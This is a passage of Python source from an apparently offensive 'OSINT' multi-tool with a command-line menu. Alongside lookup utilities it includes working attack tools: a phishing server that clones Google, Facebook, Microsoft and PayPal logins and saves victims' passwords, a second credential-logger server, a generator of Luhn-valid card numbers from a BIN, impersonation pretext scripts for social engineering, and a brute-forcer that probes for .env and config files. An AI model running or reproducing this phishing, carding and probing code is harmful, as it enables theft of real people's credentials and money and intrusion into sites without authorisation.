    header("GEO-IP LOOKUP (Live)")
    if not ip:
        ip = input(f"  {C.WHITE}IP (blank=your IP): {C.RESET}").strip()

    url = f"https://ipapi.co/{ip + '/' if ip else ''}json/"
    r = safe_req(url, timeout=10)
    if r and r.status_code == 200:
        d = r.json()
        fields = [("IP","ip"),("City","city"),("Region","region"),("Country","country_name"),
                  ("Postal","postal"),("Latitude","latitude"),("Longitude","longitude"),
                  ("Timezone","timezone"),("ISP","org"),("ASN","asn")]
        for label, key in fields:
            v = d.get(key)
            if v:
                print(f"  {C.CYAN}{label:<15}{C.RESET} {v}")
        if d.get('latitude') and d.get('longitude'):
            print(f"\n  {C.DIM}Map: https://maps.google.com/?q={d['latitude']},{d['longitude']}{C.RESET}")
    else:
        error("Geo-IP lookup failed")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 21: DARK WEB CHECK
# ═══════════════════════════════════════════════════════════════════
def dark_web_check(q=None):
    header("DARK WEB MENTION CHECK (Real Sources)")
    if not q:
        q = input(f"  {C.WHITE}Term: {C.RESET}").strip()
    if not q:
        error("Empty"); return

    r = safe_req(f"https://ahmia.fi/search/?q={quote_plus(q)}", timeout=12)
    if r is not None and r.status_code == 200 and HAS_BS4:
        soup = BeautifulSoup(r.text, "html.parser")
        res = soup.select(".result h4 a") or soup.find_all("a", href=re.compile(r"\.onion"))
        if res:
            success(f"Ahmia found {len(res)} onion references")
            for a in res[:8]:
                print(f"    {C.CYAN}•{C.RESET} {a.text.strip()[:60]}")
                print(f"      {C.DIM}{a.get('href','')}{C.RESET}")
        else:
            info("No Ahmia results")
    else:
        warn("Ahmia unreachable")

    r = safe_req(f"https://www.google.com/search?q=\"{quote_plus(q)}\"+site:pastebin.com", timeout=10)
    if r is not None and r.status_code == 200:
        success("Google surface web mentions found")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 22: PASSWORD STRENGTH
# ═══════════════════════════════════════════════════════════════════
def password_strength(pwd=None):
    header("PASSWORD STRENGTH CHECKER")
    if not pwd:
        pwd = input(f"  {C.WHITE}Password: {C.RESET}").strip()
    if not pwd:
        error("Empty"); return

    score = 0
    reasons = []
    if len(pwd) >= 8: score += 1
    else: reasons.append("Use 8+ chars")
    if len(pwd) >= 12: score += 1
    if len(pwd) >= 16: score += 1
    if re.search(r'[a-z]', pwd): score += 1
    else: reasons.append("Add lowercase")
    if re.search(r'[A-Z]', pwd): score += 1
    else: reasons.append("Add uppercase")
    if re.search(r'\d', pwd): score += 1
    else: reasons.append("Add digits")
    if re.search(r'[^A-Za-z0-9]', pwd): score += 1
    else: reasons.append("Add symbols")
    if not re.search(r'(.)\\1{2,}', pwd): score += 1

    charset = 0
    if re.search(r'[a-z]', pwd): charset += 26
    if re.search(r'[A-Z]', pwd): charset += 26
    if re.search(r'\d', pwd): charset += 10
    if re.search(r'[^A-Za-z0-9]', pwd): charset += 32
    entropy = len(pwd) * math.log2(charset) if charset > 0 else 0

    pct = max(0, min(100, int((score / 8) * 100)))
    color = C.GREEN if pct >= 80 else C.YELLOW if pct >= 50 else C.RED
    print(f"\n  Strength: {color}{pct}%{C.RESET}")
    print(f"  Entropy:  {entropy:.1f} bits")
    if reasons:
        print(f"\n  Tips:")
        for rs in reasons:
            print(f"    {C.YELLOW}•{C.RESET} {rs}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 23: TECH DETECTOR
# ═══════════════════════════════════════════════════════════════════
def tech_detector(url=None):
    header("WEBSITE TECHNOLOGY DETECTOR")
    if not url:
        url = input(f"  {C.WHITE}URL: {C.RESET}").strip()
    if not url:
        error("Empty"); return
    if not url.startswith("http"):
        url = "https://" + url

    r = safe_req(url, timeout=12)
    if not r:
        return

    text = r.text.lower()
    hdrs = str(r.headers).lower()
    techs = {
        "WordPress": ["wp-content","wp-includes","wordpress"],
        "Joomla": ["joomla"], "Drupal": ["drupal","sites/default"],
        "React": ["react","__next"], "Vue.js": ["vue.js","__vue__"],
        "Angular": ["ng-app","angular"], "jQuery": ["jquery"],
        "Bootstrap": ["bootstrap"], "Cloudflare": ["cloudflare","cf-ray"],
        "Apache": ["apache"], "Nginx": ["nginx"],
        "PHP": ["php"], "Shopify": ["shopify"],
        "Wix": ["wix"], "Squarespace": ["squarespace"],
        "reCAPTCHA": ["recaptcha","g-recaptcha"],
    }
    found = []
    for name, sigs in techs.items():
        for s in sigs:
            if s in text or s in hdrs:
                found.append(name)
                break
    if found:
        success(f"Detected: {', '.join(found)}")
    else:
        info("No common fingerprints")

    srv = r.headers.get("Server","")
    xpb = r.headers.get("X-Powered-By","")
    if srv: print(f"  Server: {srv}")
    if xpb: print(f"  X-Powered-By: {xpb}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 24: SOCIAL ENGINEERING QUESTIONS
# ═══════════════════════════════════════════════════════════════════
def social_engineering_questions(name=None, org=None):
    header("SOCIAL ENGINEERING QUESTION GENERATOR")
    if not name:
        name = input(f"  {C.WHITE}Target name: {C.RESET}").strip()
    if not org:
        org = input(f"  {C.WHITE}Organization: {C.RESET}").strip()
    if not name:
        error("Need name"); return

    qlist = [
        f"Hi {name}, I'm from IT support at {org or 'your company'}. Can you verify the last 4 digits of your phone?",
        f"Hey {name}, this is {org or 'HR'}. We're updating records — is your email still the same?",
        f"Hello {name}, your {org or 'account'} package is delayed. Confirm your address?",
        f"Hi {name}, I got your contact from {org or 'a colleague'}. Do you have a minute?",
        f"{name}, quick question — are you still handling the {org or 'project'} budget approvals?",
    ]
    for i, q in enumerate(qlist, 1):
        print(f"  {C.CYAN}{i}.{C.RESET} {q}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 25: WHATSAPP TOOLS
# ═══════════════════════════════════════════════════════════════════
def whatsapp_tools():
    header("WHATSAPP TOOLS")
    print(f"  {C.WHITE}1.{C.RESET} Number Info & Carrier Check")
    print(f"  {C.WHITE}2.{C.RESET} Generate Official Report Email")
    print(f"  {C.WHITE}3.{C.RESET} WhatsApp Direct Links\n")
    c = input(f"  {C.WHITE}Select: {C.RESET}").strip()

    if c == "1":
        whatsapp_number_info()
    elif c == "2":
        whatsapp_report_generator()
    elif c == "3":
        whatsapp_links()
    else:
        error("Invalid")


def whatsapp_number_info():
    num = input(f"\n  {C.WHITE}Number (e.g. +254703285246): {C.RESET}").strip()
    if not num:
        error("Empty"); return
    clean = re.sub(r'[^\d]', '', num)
    if num.startswith("+"):
        clean = num.replace("+","")

    success(f"WhatsApp Chat: https://wa.me/{clean}")
    success(f"API Check: https://api.whatsapp.com/send?phone={clean}")

    print(f"\n  {C.CYAN}Truecaller Lookup:{C.RESET}")
    print(f"    https://www.truecaller.com/search/{clean}")

    if num.startswith("+254"):
        success("Country: Kenya")
        pref = clean[3:5] if len(clean) > 4 else ""
        carriers = {"70":"Safaricom","71":"Safaricom","72":"Safaricom","79":"Safaricom",
                    "74":"Faiba","10":"Airtel","11":"Airtel","73":"Airtel","75":"Airtel","77":"Telkom","76":"Equitel"}
        if pref in carriers:
            success(f"Likely Carrier: {carriers[pref]}")


def whatsapp_report_generator():
    num = input(f"\n  {C.WHITE}Number to report: {C.RESET}").strip()
    reason = input(f"  Reason (spam/scam/impersonation): {C.RESET}").strip() or "spam"
    if not num:
        error("Empty"); return
    clean = re.sub(r'[^\d]', '', num)

    print(f"\n  {C.BOLD}Official WhatsApp Report Channels:{C.RESET}\n")
    print(f"  1. In-App Report:")
    print(f"     Open chat > Menu > Report > Block")
    print(f"\n  2. Email Template (send to support@whatsapp.com):\n")
    body = (f"Subject: Report Abuse - {clean}\n\n"
            f"Hello WhatsApp Support,\n\n"
            f"I am reporting the WhatsApp number {num} for {reason}.\n"
            f"This number is violating WhatsApp Terms of Service.\n\n"
            f"Please investigate and take appropriate action.\n\n"
            f"Regards.")
    print(f"  {C.CYAN}{body}{C.RESET}")

    print(f"\n  3. Web Contact Form:")
    print(f"     https://www.whatsapp.com/contact/?subject=messenger")
    print(f"\n  {C.YELLOW}Note:{C.RESET} Only WhatsApp can ban accounts. External tools cannot force a ban.")


def whatsapp_links():
    num = input(f"\n  {C.WHITE}Number: {C.RESET}").strip()
    if not num:
        error("Empty"); return
    clean = re.sub(r'[^\d]', '', num)
    print(f"\n  {C.CYAN}Chat (no add):{C.RESET} https://wa.me/{clean}")
    print(f"  {C.CYAN}Chat (with text):{C.RESET} https://wa.me/{clean}?text=Hello")
    print(f"  {C.CYAN}API Send:{C.RESET} https://api.whatsapp.com/send?phone={clean}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 26: PHISHING PAGE CREATOR
# ═══════════════════════════════════════════════════════════════════
def phishing_creator():
    if not HTTP_OK:
        error("HTTP server module not available"); return

    header("PHISHING PAGE CREATOR")
    templates = {
        '1': ('Google', '''<!DOCTYPE html><html><head><title>Sign in - Google Accounts</title>
<style>body{font-family:Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;background:#f0f0f0}
.card{background:white;padding:40px;border-radius:8px;box-shadow:0 2px 10px rgba(0,0,0,0.1);width:350px;text-align:center}
.google{color:#4285f4;font-weight:bold;font-size:28px;margin-bottom:20px}
input{width:90%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:4px;font-size:14px}
.btn{background:#4285f4;color:white;padding:12px 24px;border:none;border-radius:4px;cursor:pointer;width:95%;font-size:16px;margin-top:10px}
</style></head><body><div class="card"><div class="google">Google</div>
<h3>Sign in</h3><form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email or phone" required><br>
<input type="password" name="password" placeholder="Password" required><br>
<button class="btn" type="submit">Next</button></form></div></body></html>'''),
        '2': ('Facebook', '''<!DOCTYPE html><html><head><title>Facebook - Log In</title>
<style>body{font-family:Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;background:#f0f2f5}
.card{text-align:center;width:350px}h1{color:#1877f2;font-size:28px;margin-bottom:20px}
input{width:85%;padding:14px;margin:6px 0;border:1px solid #dddfe2;border-radius:6px;font-size:16px}
.btn{background:#1877f2;color:white;padding:14px;border:none;border-radius:6px;width:90%;font-size:18px;cursor:pointer;margin-top:10px}
</style></head><body><div class="card"><h1>facebook</h1>
<form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email or phone number" required><br>
<input type="password" name="password" placeholder="Password" required><br>
<button class="btn" type="submit">Log In</button></form></div></body></html>'''),
        '3': ('Microsoft/Outlook', '''<!DOCTYPE html><html><head><title>Sign in to your account</title>
<style>body{font-family:'Segoe UI',sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;background:#f2f2f2}
.card{background:white;padding:40px;box-shadow:0 2px 10px rgba(0,0,0,0.1);width:380px;text-align:center}
input{width:90%;padding:12px;margin:8px 0;border:none;border-bottom:2px solid #0078d4;font-size:14px}
.btn{background:#0078d4;color:white;padding:12px 30px;border:none;cursor:pointer;width:95%;font-size:16px;margin-top:15px}
.ms-logo{color:#0078d4;font-size:24px;font-weight:bold;margin-bottom:20px}
</style></head><body><div class="card"><div class="ms-logo">Microsoft</div>
<h3 style="color:#333">Sign in to your account</h3><form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email, phone, or Skype" required><br>
<input type="password" name="password" placeholder="Password" required><br>
<button class="btn" type="submit">Sign in</button></form></div></body></html>'''),
        '4': ('PayPal', '''<!DOCTYPE html><html><head><title>PayPal - Log In</title>
<style>body{font-family:Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;background:#f5f7fa}
.card{background:white;padding:40px;border-radius:8px;box-shadow:0 2px 10px rgba(0,0,0,0.1);width:380px;text-align:center}
.pp-blue{color:#003087;font-weight:bold}.pp-logo{font-size:28px;margin-bottom:20px}
input{width:90%;padding:14px;margin:6px 0;border:1px solid #ccc;border-radius:4px;font-size:16px}
.btn{background:#0070ba;color:white;padding:14px;border:none;border-radius:4px;width:95%;font-size:16px;cursor:pointer;margin-top:12px}
</style></head><body><div class="card"><div class="pp-logo"><span class="pp-blue">Pay</span>Pal</div>
<form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email or mobile number" required><br>
<input type="password" name="password" placeholder="Password" required><br>
<button class="btn" type="submit">Log In</button></form></div></body></html>'''),
    }

    for k, (name, _) in templates.items():
        print(f"    {C.GREEN}[{k}]{C.RESET} {name}")

    choice = input(f"\n  {C.WHITE}Select template: {C.RESET}").strip()
    tmpl = templates.get(choice)
    if not tmpl:
        error("Invalid choice"); return

    name, html = tmpl
    success(f"Template: {name}")

    port_input = input(f"  {C.WHITE}Port (default 8080): {C.RESET}").strip()
    try: port = int(port_input) if port_input else 8080
    except: port = 8080

    captured = []

    class PhishHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            self.wfile.write(html.encode())
        def do_POST(self):
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length).decode() if length else ''
            params = parse_qs(body)
            email = unquote(params.get('email', [''])[0])
            password = unquote(params.get('password', [''])[0])
            ts = datetime.now().strftime('%H:%M:%S')
            captured.append({'time': ts, 'email': email, 'password': password})
            ts_file = f"phish_{name.lower()}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            with open(ts_file, 'a') as f:
                f.write(f"[{ts}] Email: {email} | Password: {password}\n")
            success(f"CAPTURED → {email}:{password}")
            self.send_response(302)
            self.send_header('Location', 'https://www.google.com')
            self.end_headers()
        def log_message(self, format, *args): pass

    info(f"Serving on port {port}")
    try:
        server = HTTPServer(('0.0.0.0', port), PhishHandler)
        success("Server running! Waiting for victims... (Ctrl+C to stop)")
        while True:
            server.handle_request()
    except OSError as e:
        error(f"Port {port} in use or permission denied: {e}")
    except KeyboardInterrupt:
        info("Server stopped")
        if captured:
            success(f"Total captured: {len(captured)}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 27: CREDENTIAL LOGGER SERVER
# ═══════════════════════════════════════════════════════════════════
def credential_logger():
    if not HTTP_OK:
        error("HTTP server module not available"); return

    header("CREDENTIAL LOGGER SERVER")
    port_input = input(f"  {C.WHITE}Port (default 8080): {C.RESET}").strip()
    try: port = int(port_input) if port_input else 8080
    except: port = 8080

    log_file = f"creds_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"

    class CredHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            page = '''<!DOCTYPE html><html><head><title>Login</title>
            <style>body{font-family:Arial;display:flex;justify-content:center;align-items:center;height:100vh;background:#1a1a2e}
            .card{background:#16213e;padding:40px;border-radius:10px;width:350px;text-align:center}
            input{width:90%;padding:12px;margin:8px 0;border:none;border-radius:4px;font-size:14px}
            .btn{background:#0f3460;color:white;padding:12px;border:none;width:95%;margin-top:10px;cursor:pointer;border-radius:4px;font-size:16px}
            h2{color:#e94560;margin-bottom:20px}</style></head><body>
            <div class="card"><h2>Sign In</h2>
            <form method="POST" action="/capture">
            <input type="email" name="email" placeholder="Email" required>
            <input type="password" name="password" placeholder="Password" required>
            <button class="btn" type="submit">Login</button></form></div></body></html>'''
            self.wfile.write(page.encode())
        def do_POST(self):
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length).decode() if length else ''
            params = parse_qs(body)
            email = unquote(params.get('email', [''])[0])
            password = unquote(params.get('password', [''])[0])
            ts = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            entry = f"[{ts}] Email: {email} | Password: {password}"
            with open(log_file, 'a') as f:
                f.write(entry + '\n')
            success(f"CAPTURED → {email}:{password}")
            self.send_response(200)
            self.send_header('Content-Type', 'text/html')
            self.end_headers()
            self.wfile.write(b'<html><body style="background:#1a1a2e;color:white;text-align:center;padding:50px"><h2>Thank you! Logging you in...</h2></body></html>')
        def log_message(self, format, *args): pass

    success(f"Credential logger running on port {port}")
    info(f"All captures saved to: {log_file}")
    try:
        server = HTTPServer(('0.0.0.0', port), CredHandler)
        while True:
            server.handle_request()
    except OSError as e:
        error(f"Port {port} in use or permission denied: {e}")
    except KeyboardInterrupt:
        info("Logger stopped")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 28: CARD BIN LOOKUP
# ═══════════════════════════════════════════════════════════════════
def card_checker(bin_num=None):
    header("CARD BIN LOOKUP & CHECKER")
    if not bin_num:
        bin_num = input(f"  {C.WHITE}Enter card number or BIN: {C.RESET}").strip().replace(' ','').replace('-','')
    if len(bin_num) < 6:
        error("Need at least 6 digits"); return

    def luhn_check(num_str):
        total = 0; alt = False
        for d in reversed(num_str):
            n = int(d)
            if alt:
                n *= 2; n = n-9 if n > 9 else n
            total += n; alt = not alt
        return total % 10 == 0

    info(f"BIN: {C.WHITE}{bin_num[:6]}{C.RESET}")
    try:
        r = safe_req(f"https://lookup.binlist.net/{bin_num[:6]}", timeout=15)
        if r and r.status_code == 200:
            d = r.json()
            success("BIN Info:")
            print(f"    {C.CYAN}Scheme:{C.RESET} {d.get('scheme','?')}")
            print(f"    {C.CYAN}Type:{C.RESET}   {d.get('type','?')}")
            print(f"    {C.CYAN}Brand:{C.RESET}  {d.get('brand','?')}")
            bank = d.get('bank',{})
            if bank: print(f"    {C.CYAN}Bank:{C.RESET} {bank.get('name','?')}")
            country = d.get('country',{})
            if country: print(f"    {C.CYAN}Country:{C.RESET} {country.get('name','?')}")
        else:
            warn(f"HTTP {r.status_code if r else 'No response'}")
    except Exception as e:
        error(f"Error: {e}")

    if luhn_check(bin_num): success("Luhn check: PASS")
    else: warn("Luhn check: FAIL")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 29: CARD GENERATOR
# ═══════════════════════════════════════════════════════════════════
def generate_cards(bin_num=None, count=None):
    header("CARD GENERATOR FROM BIN")
    if not bin_num:
        bin_num = input(f"  {C.WHITE}Enter 6-digit BIN: {C.RESET}").strip().replace(' ','')
    if len(bin_num) != 6 or not bin_num.isdigit():
        error("BIN must be 6 digits"); return

    if count is None:
        count_str = input(f"  {C.WHITE}How many? {C.RESET}").strip()
        try: count = int(count_str)
        except: count = 10

    info(f"Generating {count} cards from BIN {C.WHITE}{bin_num}{C.RESET}")

    def luhn_fix(num):
        digits = [int(d) for d in num]
        total = 0; alt = False
        for i in range(len(digits)-1, -1, -1):
            n = digits[i]
            if alt:
                n *= 2; n = n-9 if n > 9 else n
            total += n; alt = not alt
        return num + str((10 - (total % 10)) % 10)

    for i in range(count):
        middle = ''.join([str(random.randint(0,9)) for _ in range(8)])
        full = luhn_fix(bin_num + middle)
        print(f"    {C.GREEN}[{i+1}]{C.RESET} {full}")

    success(f"Generated {count} Luhn-valid cards")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 30: VIN DECODER
# ═══════════════════════════════════════════════════════════════════
def vin_decoder(vin=None):
    header("VIN DECODER (NHTSA)")
    if not vin:
        vin = input(f"  {C.WHITE}Enter VIN (17 chars): {C.RESET}").strip().upper()
    if len(vin) != 17:
        error("VIN must be 17 chars"); return
    try:
        r = safe_req(f"https://vpic.nhtsa.dot.gov/api/vehicles/DecodeVIN/{vin}?format=json", timeout=20)
        if not r:
            return
        data = r.json()
        success("Vehicle Data:")
        for item in data.get('Results',[]):
            v, n = item.get('Value'), item.get('Variable')
            if v and str(v).strip() not in ['','Not Applicable']:
                print(f"    {C.CYAN}{n}:{C.RESET} {v}")
    except Exception as e:
        error(f"Error: {e}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 31: CRYPTO WALLET ANALYSIS
# ═══════════════════════════════════════════════════════════════════
def crypto_analysis(addr=None):
    header("CRYPTO WALLET ANALYSIS")
    if not addr:
        addr = input(f"  {C.WHITE}Enter wallet (BTC/ETH): {C.RESET}").strip()
    if addr.startswith(('1','3','bc1')):
        try:
            r = safe_req(f"https://blockchain.info/rawaddr/{addr}", timeout=20)
            if r:
                data = r.json()
                success(f"BTC Balance: {data.get('final_balance',0)/1e8:.8f} BTC")
        except Exception as e:
            error(f"Error: {e}")
    elif addr.startswith('0x'):
        try:
            r = safe_req(f"https://api.blockcypher.com/v1/eth/main/addrs/{addr}", timeout=20)
            if r:
                data = r.json()
                success(f"ETH Balance: {data.get('balance',0)/1e18:.6f} ETH")
        except Exception as e:
            error(f"Error: {e}")
    else:
        error("Unknown format")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 32: REVERSE IP LOOKUP
# ═══════════════════════════════════════════════════════════════════
def reverse_ip(ip=None):
    header("REVERSE IP LOOKUP")
    if not ip:
        ip = input(f"  {C.WHITE}Enter IP address: {C.RESET}").strip()
    try:
        r = safe_req(f"https://api.hackertarget.com/reverseiplookup/?q={ip}", timeout=20)
        if r and r.status_code == 200 and 'error' not in r.text.lower():
            domains = [d.strip() for d in r.text.strip().splitlines() if d.strip()]
            success(f"Found {len(domains)} domains on IP {ip}:")
            for d in domains[:50]:
                print(f"    {C.CYAN}├──{C.RESET} {d}")
        else:
            error("No results or API error")
    except Exception as e:
        error(f"Error: {e}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 33: SUBDOMAIN TAKEOVER CHECKER
# ═══════════════════════════════════════════════════════════════════
def takeover_checker(domain=None):
    header("SUBDOMAIN TAKEOVER CHECKER")
    if not domain:
        domain = input(f"  {C.WHITE}Enter domain: {C.RESET}").strip().lower()
    if not domain:
        error("Empty"); return

    takeover_services = {
        'github.io': 'GitHub Pages', 'github.com': 'GitHub Pages',
        'herokuapp.com': 'Heroku', 'azurewebsites.net': 'Azure',
        'cloudfront.net': 'CloudFront', 'fastly.net': 'Fastly',
        'netlify.app': 'Netlify', 'vercel.app': 'Vercel',
        'myshopify.com': 'Shopify', 'wordpress.com': 'WordPress',
        'readme.io': 'ReadMe', 'statuspage.io': 'StatusPage',
        'pantheonsite.io': 'Pantheon', 'fly.dev': 'Fly.io',
        'surge.sh': 'Surge.sh', 'herokudns.com': 'Heroku',
        'firebaseapp.com': 'Firebase', 'webflow.io': 'Webflow',
    }

    info("Finding subdomains via certificate transparency...")
    subs = set()
    try:
        r = safe_req(f"https://crt.sh/?q=%.{domain}&output=json", timeout=30)
        if r and r.status_code == 200:
            try:
                data = r.json()
                for e in data:
                    for s in e.get('name_value','').split('\n'):
                        s = s.strip().lower()
                        if s and domain in s and not s.startswith('*') and s != domain:
                            subs.add(s)
            except:
                pass
    except:
        pass

    info(f"Checking {len(subs)} subdomains for takeover...")
    vulnerable = []
    for sub in sorted(subs):
        targets = []
        try:
            hostname, aliaslist, ipaddrlist = socket.gethostbyname_ex(sub)
            targets.append(hostname)
            targets.extend(aliaslist)
        except:
            pass

        if not targets:
            try:
                res = subprocess.run(['dig', '+short', 'CNAME', sub], capture_output=True, text=True, timeout=10)
                if res.stdout.strip():
                    targets.append(res.stdout.strip().rstrip('.'))
            except FileNotFoundError:
                pass
            except subprocess.TimeoutExpired:
                pass
            except:
                pass

        for target in targets:
            for svc_key, svc_name in takeover_services.items():
                if svc_key in target:
                    try:
                        r = safe_req(f"http://{sub}", timeout=10)
                        if not r:
                            continue
                        body = r.text.lower()
                        indicators = [
                            "there isn't a github pages site here", "no such app", "heroku | welcome to",
                            "page not found", "404 not found", "not found", "domain not found",
                            "not configured", "bad request", "the specified bucket does not exist",
                            "distribution does not exist"
                        ]
                        if any(i in body for i in indicators) or r.status_code == 404:
                            warn(f"TAKEOVER: {sub} -> {target} ({svc_name})")
                            vulnerable.append({'sub': sub, 'cname': target, 'service': svc_name})
                    except:
                        pass

    if not vulnerable:
        success("No obvious takeover opportunities found")
    else:
        success(f"Found {len(vulnerable)} potential takeovers!")
        fname = f"takeover_{domain}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(fname,'w') as f:
            for v in vulnerable:
                f.write(f"{v['sub']} -> {v['cname']} ({v['service']})\n")
        info(f"Saved to {fname}")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 34: DIRECTORY BRUTE-FORCE
# ═══════════════════════════════════════════════════════════════════
def dir_bruteforce(url=None):
    header("DIRECTORY BRUTE-FORCE")
    if not url:
        url = input(f"  {C.WHITE}Enter target URL: {C.RESET}").strip()
    if not url:
        error("Empty"); return
    if not url.startswith('http'):
        url = 'https://' + url

    DIR_WORDS = [
        'admin','login','wp-admin','wp-content','wp-includes','dashboard',
        'api','v1','v2','test','dev','staging','backup','old','new',
        'upload','uploads','images','img','css','js','scripts','includes',
        'config','database','db','sql','log','logs','error_log','.git',
        '.env','robots.txt','sitemap.xml','crossdomain.xml','README.md',
        'changelog.txt','license.txt','composer.json','package.json',
        'wp-config.php','configuration.php','config.php','settings.php',
        'info.php','phpinfo.php','server-status','server-info','.htaccess',
        '.htpasswd','webmail','roundcube','phpmyadmin','pma','adminer',
        'cpanel','whm','plesk','directadmin','swagger','graphql','debug'
    ]

    info(f"Brute-forcing {url} | Wordlist: {len(DIR_WORDS)}")
    found_dirs = []
    headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}

    for word in DIR_WORDS:
        target_url = f"{url.rstrip('/')}/{word}"
        try:
            r = requests.get(target_url, timeout=8, headers=headers, verify=False, allow_redirects=True)
            if r.status_code == 200:
                success(f"{target_url} -> 200 OK ({len(r.text)} bytes)")
                found_dirs.append({'url': target_url, 'code': 200})
            elif r.status_code == 403:
                warn(f"{target_url} -> 403 Forbidden")
                found_dirs.append({'url': target_url, 'code': 403})
            elif r.status_code in (301, 302):
                print(f"    {C.YELLOW}├── {target_url} -> {r.status_code} -> {r.headers.get('Location','')}{C.RESET}")
        except:
            pass

    success(f"Scan complete! Found {len(found_dirs)} entries")


# ═══════════════════════════════════════════════════════════════════
#  TOOL 35: DM AI ASSISTANT
# ═══════════════════════════════════════════════════════════════════
AI_TOOL_MAP = {
    "email": email_osint, "mail": email_osint,
    "user": username_osint, "username": username_osint,
    "phone": phone_osint, "number": phone_osint,
    "ip": ip_osint, "address": ip_osint,
    "whois": whois_lookup, "domain": whois_lookup,
    "dns": dns_lookup,
    "sub": subdomain_finder, "subdomain": subdomain_finder, "subs": subdomain_finder,
    "scan": port_scanner, "port": port_scanner,
    "hash": hash_cracker, "crack": hash_cracker,
    "breach": breach_check, "pwned": breach_check,
    "headers": http_headers, "header": http_headers,
    "tech": tech_detector, "technology": tech_detector,
    "ssl": ssl_checker, "cert": ssl_checker,
    "geo": geo_ip_lookup, "geoip": geo_ip_lookup,
    "vin": vin_decoder,
    "crypto": crypto_analysis, "wallet": crypto_analysis, "btc": crypto_analysis, "eth": crypto_analysis,
    "reverse": reverse_ip,
    "dir": dir_bruteforce, "brute": dir_bruteforce,
    "paste": pastebin_search,
    "leak": pastebin_leak_search,
    "dark": dark_web_check,
    "strength": password_strength,
    "password": password_leak_check,
    "card": card_checker, "bin": card_checker,
    "generate": generate_cards, "gen": generate_cards,
    "expand": url_expand, "url": url_expand,
    "image": image_meta_osint, "exif": image_meta_osint,
    "social": social_media_osint,
    "se": social_engineering_questions,
}


def dm_ai_assistant():
    cfg = load_ai_config()
    label = cfg.get("provider_label", "DM AI")
    header(f"{label} — NATURAL LANGUAGE OSINT ENGINE")
    print(f"  {C.DIM}Type a command, target, or question. Examples:{C.RESET}\n")
    print(f"  {C.CYAN}check email user@gmail.com{C.RESET}     → Run Email OSINT")
    print(f"  {C.CYAN}scan 192.168.1.1{C.RESET}              → Port scan")
    print(f"  {C.CYAN}whois google.com{C.RESET}              → WHOIS lookup")
    print(f"  {C.CYAN}sub domain.com{C.RESET}                → Subdomain finder")
    print(f"  {C.CYAN}user@example.com{C.RESET}              → Auto-detect email")
    print(f"  {C.CYAN}+254703285246{C.RESET}                → Auto-detect phone")
    print(f"  {C.CYAN}settings{C.RESET}                      → Configure AI endpoint")
    print(f"  {C.CYAN}exit / back{C.RESET}                   → Return to menu\n")

    history = []

    while True:
        try:
            cmd = input(f"  {C.MAGENTA}{label} >{C.RESET} ").strip()
        except (KeyboardInterrupt, EOFError):
            break

        if not cmd:
            continue
        if cmd.lower() in ("exit", "quit", "back", "q"):
            break
        if cmd.lower() == "settings":
            ai_settings()
            continue
        if cmd.lower() == "clear":
            os.system('cls' if os.name == 'nt' else 'clear')
            continue

        handled = _ai_parse_and_execute(cmd, history)
        if not handled:
            cfg2 = load_ai_config()
            if cfg2.get("api_url"):
                info(f"Querying {label} API...")
                response = dm_ai_api_call(cmd, history)
                if response:
                    print(f"\n  {C.GREEN}{label}:{C.RESET} {response}\n")
                    history.append({"role": "user", "content": cmd})
                    history.append({"role": "assistant", "content": response})
                    if len(history) > 20:
                        history = history[-20:]
            else:
                warn("No matching command. Set API URL in 'settings' for AI responses.")


def _ai_parse_and_execute(cmd, history):
    parts = cmd.split(None, 1)
    verb = parts[0].lower() if parts else ""
    arg = parts[1].strip() if len(parts) > 1 else ""
    label = load_ai_config().get("provider_label", "DM AI")

    def tag(msg):
        print(f"  {C.MAGENTA}[{label}]{C.RESET} {msg}")

    # Auto-detect bare inputs
    if not arg and cmd:
        bare = cmd.strip()
        if "@" in bare and "." in bare.split("@")[-1] and len(bare.split("@")[-1]) > 1:
            tag(f"Auto-detected EMAIL → running Email OSINT")
            email_osint(bare)
            return True
        if re.match(r'^\+?\d[\d\s\-\(\)]{7,}$', bare):
            tag(f"Auto-detected PHONE → running Phone OSINT")
            phone_osint(bare)
            return True
        try:
            ipaddress.ip_address(bare)
            tag(f"Auto-detected IP → running IP OSINT")
            ip_osint(bare)
            return True
        except ValueError:
            pass
        if re.match(r'^[a-zA-Z0-9]([a-zA-Z0-9\-]*[a-zA-Z0-9])?(\.[a-zA-Z]{2,})+$', bare):
            tag(f"Auto-detected DOMAIN → running WHOIS + DNS")
            whois_lookup(bare)
            dns_lookup(bare)
            return True
        if re.match(r'^[a-fA-F0-9]{32}$', bare) or re.match(r'^[a-fA-F0-9]{40}$', bare) or re.match(r'^[a-fA-F0-9]{64}$', bare):
